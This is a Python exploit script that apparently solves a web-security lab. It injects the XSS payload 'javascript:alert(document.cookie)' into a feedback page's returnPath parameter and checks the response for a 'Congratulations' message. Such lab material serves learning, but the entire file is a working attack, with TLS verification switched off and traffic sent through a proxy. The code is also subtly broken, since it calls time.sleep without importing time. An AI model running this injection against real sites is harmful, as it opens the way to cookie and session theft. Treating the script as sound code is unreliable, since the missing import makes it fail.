import requests
import sys
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
proxies = {'http': 'http://127.0.0.1:8080', 'https': 'http://127.0.0.1:8080'}

def xss(s, url):
    payload = "javascript:alert(document.cookie)"
    r = s.get(url + f"/feedback?returnPath={payload}", verify=False, proxies=proxies, timeout=10)
    print("[*] Performing XSS in href attribute to trigger an alert") 
    print(f"[+] Payload is: {payload}")
    return True

def check_solved(s, url, retries=3, delay=1.5):
    for attempt in range(retries):
        r = s.get(url + "/", verify=False, proxies=proxies, timeout=10)
        if "Congratulations" in r.text:
            print("[+] Lab solved!")
            return True
        if attempt < retries - 1:
            time.sleep(delay)
    print("[-] Lab not solved yet")
    return False    

def main():
    if len(sys.argv) != 2:
        print(f"[+] Usage: {sys.argv[0]} <URL>")
        sys.exit(0)

    url = sys.argv[1].strip().rstrip("/")
    s = requests.Session()

    xss(s, url)
    check_solved(s, url)

if __name__ == "__main__":
    main()